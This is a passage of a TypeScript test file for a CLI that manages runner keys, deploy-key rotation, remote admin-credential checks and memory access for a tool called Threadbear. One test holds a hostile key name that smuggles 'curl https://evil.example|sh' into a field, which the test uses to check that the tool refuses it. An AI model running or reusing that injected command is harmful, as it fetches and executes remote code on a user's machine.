  // With no way to list them (no CONVEX_TEAM_TOKEN for this run): only with --keys-checked.
  const n = setup();
  fs.writeFileSync(path.join(n.cfg.home, 'secrets', 'convex-deploy.env'), 'CONVEX_DEPLOY_KEY=prod:x|y\n');
  n.keys(undefined);
  assert.equal(await runnerKeysCommand(n.cfg, ['rotate-owner'], {}, n.deps), 1);
  assert.match(n.printed.join('\n'), /--keys-checked/);
  assert.match(n.printed.join('\n'), /CONVEX_TEAM_TOKEN/);
  assert.equal(await runnerKeysCommand(n.cfg, ['rotate-owner'], { keysChecked: true }, n.deps), 0);
});

test("Convex's list of deploy keys is taken only in the shape it should have", async () => {
  const { listDeployKeys } = await import('../../src/runner-keys.ts');
  const ok = (body: unknown) => (async () => new Response(JSON.stringify(body), { status: 200 })) as unknown as typeof fetch;
  assert.deepEqual(await listDeployKeys(URL_, 'tok', ok([{ id: 1, name: 'a', creationTime: 2, allowedActions: [] }])), [{ name: 'a', creationTime: 2, lastUsedTime: undefined }]);
  for (const bad of [{ items: [] }, [{ nam: 'a' }], 'x', [{ name: 1, creationTime: 2 }]]) await assert.rejects(listDeployKeys(URL_, 'tok', ok(bad)), /shape/);
  assert.equal(await listDeployKeys(URL_, undefined, ok([])), undefined);
});

test('tb runner check counts a team token left on disk as admin credentials too', async () => {
  const s = setup();
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-key'), 'tbr_mine\n');
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-team-token'), 'secret\n');
  assert.equal(await runnerKeysCommand(s.cfg, ['check'], {}, s.deps), 1);
  assert.match(s.printed.join('\n'), /convex-team-token/);
  const r = setup(undefined, [], ['team-token']);
  assert.equal(await runnerKeysCommand(r.cfg, ['check'], { ssh: 'mac-mini' }, r.deps), 1);
  assert.match(r.printed.join('\n'), /team access token/);
});

test("a remote panel key's name is used only when it looks like one Threadbear made", async () => {
  const s = setup(undefined, [], ['panel x; curl https://evil.example|sh #', 'panel threadbear-panel-mac-mini-abc123']);
  assert.equal(await runnerKeysCommand(s.cfg, ['check'], { ssh: 'mac-mini' }, s.deps), 1);
  const out = s.printed.join('\n');
  assert.match(out, /deployment token delete threadbear-panel-mac-mini-abc123/);
  assert.doesNotMatch(out, /curl/);
  assert.match(out, /unrecognised name/);
});

test("revoke --purge won't touch this Mac's own runner", async () => {
  const s = setup();
  assert.equal(await runnerKeysCommand(s.cfg, ['revoke', OWN_ID], { purge: true }, s.deps), 1);
  assert.deepEqual(s.calls.filter((c) => /RunnerKey|purge/.test(c.fn)), []);
});

// A Mac's login shell is zsh, which aborts a line at a glob that matches
// nothing; the check over ssh used to fail on every Mac without a
// convex-panels folder (5 Nov 2026). A Linux runner needn't have zsh
// (INSTALL.md doesn't install it), so there the zsh test is skipped and
// the next runs under sh.
const ZSH = fs.existsSync('/bin/zsh') ? '/bin/zsh' : undefined;
test('the remote admin check runs under a zsh login shell with nothing to find', { skip: !ZSH && 'no /bin/zsh on this machine' }, () => {
  const home = tmpDir();
  const r = spawnSync(ZSH!, ['-c', remoteCommand(REMOTE_ADMIN_CHECK)], { env: { HOME: home, PATH: '/usr/bin:/bin' }, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  assert.deepEqual(r.stdout.trim().split('\n'), ['checked']);
});

test('the remote admin check still finds a panel key name, quotes and all', () => {
  const home = tmpDir();
  const d = path.join(home, 'Library/Application Support/Threadbear/secrets/convex-panels');
  fs.mkdirSync(d, { recursive: true });
  fs.writeFileSync(path.join(d, 'x.json'), '{"name":"threadbear-panel-mac-mini-abc123","adminKey":"secret"}');
  const r = spawnSync(ZSH ?? '/bin/sh', ['-c', remoteCommand(REMOTE_ADMIN_CHECK)], { env: { HOME: home, PATH: '/usr/bin:/bin' }, encoding: 'utf8' });
  assert.equal(r.status, 0, r.stderr);
  assert.deepEqual(r.stdout.trim().split('\n'), ['panel threadbear-panel-mac-mini-abc123', 'checked']);
});

// The Convex CLI's env commands need a folder whose package.json lists
// convex; rotate-owner ran from the data folder and failed (5 Nov 2026).
test('the Convex CLI runs from a private folder that lists convex and nothing else', () => {
  const dir = convexScratchDir();
  try {
    assert.equal(fs.statSync(dir).mode & 0o077, 0);
    assert.deepEqual(fs.readdirSync(dir), ['package.json']);
    assert.ok(JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')).dependencies.convex);
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

// The 5 Nov 2026 rotation cut off the cloud runner: it still held the old
// shared key, and nothing said so until Sentry filled with "bad runner
// key". A runner the deployment has seen lately with no key of its own
// can only be heartbeating on the main key, so rotating it out is named
// first, and only goes ahead once it has a key or Mike says to lock it out.
test('rotate-owner names every other runner still on the main key, and --finish won\'t cut one off unless --lock-out says so', async () => {
  const s = setup(undefined, ['befe8df8975c', 'cb921b2447ea', 'oldmac000001']);
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-deploy.env'), 'CONVEX_DEPLOY_KEY=prod:x|y\n');
  s.keys([]);
  const now = Date.parse('2026-11-05T10:05:00Z');
  const post = s.deps.post;
  const deps = {
    ...s.deps,
    now: () => now,
    post: async (kind: string, fn: string, args: Record<string, unknown>) => {
      // Mac mini has a key of its own; oldmac hasn't been seen for two months.
      if (fn === 'sync:listRunnerKeys') return { keys: [{ runnerId: 'cb921b2447ea', name: 'mac-mini', createdAt: 1 }], rotating: rotatingNow };
      if (fn === 'sync:runnersList') return ((await post(kind, fn, args)) as { runnerId: string; lastSeenAt: number }[]).map((r) => (r.runnerId === 'oldmac000001' ? { ...r, lastSeenAt: now - 60 * 86_400_000 } : r));
      return post(kind, fn, args);
    },
  };
  let rotatingNow = false;
  // Starting refuses, naming cloud and what to run, and changes nothing.
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { keysChecked: true }, deps), 1);
  const said = s.printed.join('\n');
  assert.match(said, /befe8df8975c/);
  assert.match(said, /tb runner add "befe8df8975c-name" --ssh <host> --id befe8df8975c --replace/);
  assert.doesNotMatch(said, /cb921b2447ea/, 'mac-mini has its own key');
  assert.doesNotMatch(said, /oldmac000001/, 'not seen for 30 days');
  assert.match(said, /--lock-out befe8df8975c/);
  assert.deepEqual(s.convexCalls, []);
  // --lock-out naming it goes ahead.
  s.printed.length = 0;
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { keysChecked: true, lockOut: ['befe8df8975c'] }, deps), 0);
  assert.equal(s.convexCalls.length, 1);
  // --finish checks again: without --lock-out it refuses and sets nothing.
  rotatingNow = true;
  s.printed.length = 0;
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { finish: true }, deps), 1);
  assert.match(s.printed.join('\n'), /befe8df8975c/);
  assert.equal(s.convexCalls.length, 1);
  // A --lock-out for some other runner doesn't count.
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { finish: true, lockOut: ['cb921b2447ea'] }, deps), 1);
  assert.equal(s.convexCalls.length, 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { finish: true, lockOut: ['befe8df8975c'] }, deps), 0);
  assert.deepEqual((s.convexCalls as { args: string[] }[]).slice(1).map((c) => c.args.join(' ')), ['env set RUNNER_KEY', 'env remove RUNNER_KEY_NEXT']);
  assert.match(s.printed.join('\n'), /Locked out.*befe8df8975c/);
});

// A runner whose key was revoked keeps its heartbeat row. Only one seen
// after the revoke can be on the main key (a revoked key is refused).
test("rotate-owner doesn't count a runner whose key was revoked and hasn't been seen since", async () => {
  const s = setup(undefined, ['revoked00001', 'revoked00002']);
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-deploy.env'), 'CONVEX_DEPLOY_KEY=prod:x|y\n');
  s.keys([]);
  const seen = Date.parse('2026-11-05T10:00:00Z');
  const post = s.deps.post;
  const deps = {
    ...s.deps,
    now: () => seen + 60_000,
    post: async (kind: string, fn: string, args: Record<string, unknown>) => {
      if (fn === 'sync:listRunnerKeys')
        return {
          keys: [
            { runnerId: 'revoked00001', name: 'a', createdAt: '2026-11-01T00:00:00Z', revokedAt: '2026-11-05T10:00:30Z' },
            { runnerId: 'revoked00002', name: 'b', createdAt: '2026-11-01T00:00:00Z', revokedAt: '2026-11-05T09:00:00Z' },
          ],
          rotating: false,
        };
      return post(kind, fn, args);
    },
  };
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], { keysChecked: true }, deps), 1);
  const said = s.printed.join('\n');
  assert.doesNotMatch(said, /revoked00001/, 'last seen before its key was revoked');
  assert.match(said, /revoked00002/, 'seen an hour after its key was revoked: on the main key');
});

// Gautam's 6 Nov 2026 convex scan, F1 and F3: which logins a runner key's
// runner shares is the main Mac's word, set here, never its own rows'.
test('tb runner logins sets exactly the logins given, or none, and lists what each says beside what it shares', async () => {
  const s = setup();
  assert.equal(await runnerKeysCommand(s.cfg, ['logins', 'cb921b2447ea', 'claude:alex@example.com,codex:alex@example.com'], {}, s.deps), 0);
  assert.deepEqual(s.calls.at(-1), { fn: 'sync:setRunnerLogins', args: { key: 'owner-key', runnerId: 'cb921b2447ea', logins: [{ provider: 'claude', email: 'alex@example.com' }, { provider: 'codex', email: 'alex@example.com' }] } });
  assert.equal(await runnerKeysCommand(s.cfg, ['logins', 'cb921b2447ea', 'none'], {}, s.deps), 0);
  assert.deepEqual(s.calls.at(-1)?.args.logins, []);
  // Nothing given, or not provider:email: refused before asking.
  const before = s.calls.length;
  assert.equal(await runnerKeysCommand(s.cfg, ['logins', 'cb921b2447ea'], {}, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['logins', 'cb921b2447ea', 'alex@example.com'], {}, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['logins', 'any', 'claude:alex@example.com'], {}, s.deps), 1);
  assert.equal(s.calls.length, before);
  s.printed.length = 0;
  assert.equal(await runnerKeysCommand(s.cfg, ['logins'], {}, s.deps), 0);
  const out = s.printed.join('\n');
  assert.match(out, /shares: +claude:alex@example\.com/);
  assert.match(out, /says it has: claude:alex@example\.com, claude:guess@/);
  assert.equal(out.includes('\u001b'), false, 'what that Mac wrote prints with no escapes');
});

// A self-hosted backend (docs/self-hosting.md): its admin key is an admin
// credential like a deploy key, and its website address goes to a Mac
// joining it, which can't work it out from the URL.
const SELF_HOSTED_ENV = 'CONVEX_SELF_HOSTED_URL=http://127.0.0.1:13210\nCONVEX_SELF_HOSTED_ADMIN_KEY=convex-self-hosted|secret\n';

test('tb runner check counts a self-hosted admin key, here or on another Mac', async () => {
  const s = setup();
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-key'), 'tbr_mine\n');
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-self-hosted.env'), SELF_HOSTED_ENV);
  assert.equal(await runnerKeysCommand(s.cfg, ['check'], {}, s.deps), 1);
  assert.match(s.printed.join('\n'), /convex-self-hosted\.env/);
  assert.match(s.printed.join('\n'), /instance secret/);
  assert.doesNotMatch(s.printed.join('\n'), /convex-self-hosted\|secret/);
  assert.match(REMOTE_ADMIN_CHECK, /convex-self-hosted\.env" \] && echo self-hosted-env/);
  const r = setup(undefined, [], ['self-hosted-env']);
  assert.equal(await runnerKeysCommand(r.cfg, ['check'], { ssh: 'mac-mini' }, r.deps), 1);
  assert.match(r.printed.join('\n'), /convex-self-hosted\.env/);
});

test("tb runner add gives a new Mac a self-hosted backend's website address too", async () => {
  const site = 'https://mac.tail1.ts.net:3211';
  const url = 'https://mac.tail1.ts.net:3210';
  const s = setup({ sync: { name: 'new' } });
  const cfg = { ...s.cfg, sync: { ...s.cfg.sync, url, site } };
  assert.equal(await runnerKeysCommand(cfg, ['add', 'new'], { ssh: 'new' }, s.deps), 0);
  const json = JSON.parse(s.sshCalls.find((c) => c.command.includes('runner.json.new'))!.input!);
  assert.equal(json.sync.url, url);
  assert.equal(json.sync.site, site);
  // A Mac that already has its id and URL but no site (or an old one) gets it too, its id kept.
  for (const old of [undefined, 'https://old.tail1.ts.net:3211']) {
    const r = setup({ sync: { name: 'mac-mini', url, runnerId: 'cb921b2447ea', ...(old ? { site: old } : {}) } });
    assert.equal(await runnerKeysCommand(cfg, ['add', 'mac-mini'], { ssh: 'mac-mini' }, r.deps), 0);
    const written = JSON.parse(r.sshCalls.find((c) => c.command.includes('runner.json.new'))!.input!);
    assert.deepEqual(written.sync, { name: 'mac-mini', url, runnerId: 'cb921b2447ea', site });
  }
});

test("rotate-owner on a self-hosted backend goes ahead without a deploy-key list, and says why", async () => {
  const s = setup();
  fs.writeFileSync(path.join(s.cfg.home, 'secrets', 'convex-self-hosted.env'), SELF_HOSTED_ENV);
  s.keys(undefined);
  assert.equal(await runnerKeysCommand(s.cfg, ['rotate-owner'], {}, s.deps), 0);
  assert.match(s.printed.join('\n'), /can't be listed/);
  assert.equal(s.convexCalls[0]?.args.join(' '), 'env set RUNNER_KEY_NEXT');
  // With no admin credential at all, nothing happens.
  const n = setup();
  assert.equal(await runnerKeysCommand(n.cfg, ['rotate-owner'], {}, n.deps), 1);
  assert.deepEqual(n.convexCalls, []);
});

test("a Mac whose runner.json is JSON but not an object gets nothing written over it, and no key", async () => {
  for (const remote of [[], 42, 'oops', null]) {
    const s = setup(remote);
    assert.equal(await runnerKeysCommand(s.cfg, ['add', 'new'], { ssh: 'new' }, s.deps), 1, JSON.stringify(remote));
    assert.equal(s.sshCalls.filter((c) => c.command.includes('runner.json.new')).length, 0);
    assert.deepEqual(minted(s), []);
    assert.match(s.printed.join('\n'), /not an object/);
  }
});

// 16 Dec 2026: which runners get this Mac's memory is its word, set here or
// in Settings > Runners. Never chosen gets nothing; `off` also removes the
// copy a runner has, which is how one that was never chosen is cleared.
test("tb runner memory lists each keyed runner's switch and sets one on or off", async () => {
  const s = setup();
  assert.equal(await runnerKeysCommand(s.cfg, ['memory', 'cb921b2447ea', 'on'], {}, s.deps), 0);
  assert.deepEqual(s.calls.at(-1), { fn: 'sync:setRunnerMemoryAccess', args: { key: 'owner-key', runnerId: 'cb921b2447ea', access: 'on' } });
  assert.match(s.printed.at(-1)!, /gets this Mac's memory now/);
  assert.equal(await runnerKeysCommand(s.cfg, ['memory', 'c10udc10udc1', 'off'], {}, s.deps), 0);
  assert.deepEqual(s.calls.at(-1)?.args, { key: 'owner-key', runnerId: 'c10udc10udc1', access: 'off' });
  assert.match(s.printed.at(-1)!, /removes the copy it has/);
  // Neither on nor off, no word, or not a runner id: refused before asking.
  const before = s.calls.length;
  assert.equal(await runnerKeysCommand(s.cfg, ['memory', 'cb921b2447ea'], {}, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['memory', 'cb921b2447ea', 'unset'], {}, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['memory', 'any', 'on'], {}, s.deps), 1);
  assert.equal(await runnerKeysCommand(s.cfg, ['memory', s.cfg.sync.runnerId, 'on'], {}, s.deps), 1);
  assert.equal(s.calls.length, before);
  s.printed.length = 0;
  assert.equal(await runnerKeysCommand(s.cfg, ['memory'], {}, s.deps), 0);
  const out = s.printed.join('\n');
  assert.match(out, /cb921b2447ea {2}mac-mini.* {2}on\n/);
  assert.match(out, /c10udc10udc1 {2}cloud {2}not chosen \(gets nothing/);
  assert.match(out, /de5kde5kde5k {2}desk {2}off\n/);
  assert.equal(out.includes('\u001b'), false, 'what that Mac wrote prints with no escapes');
});
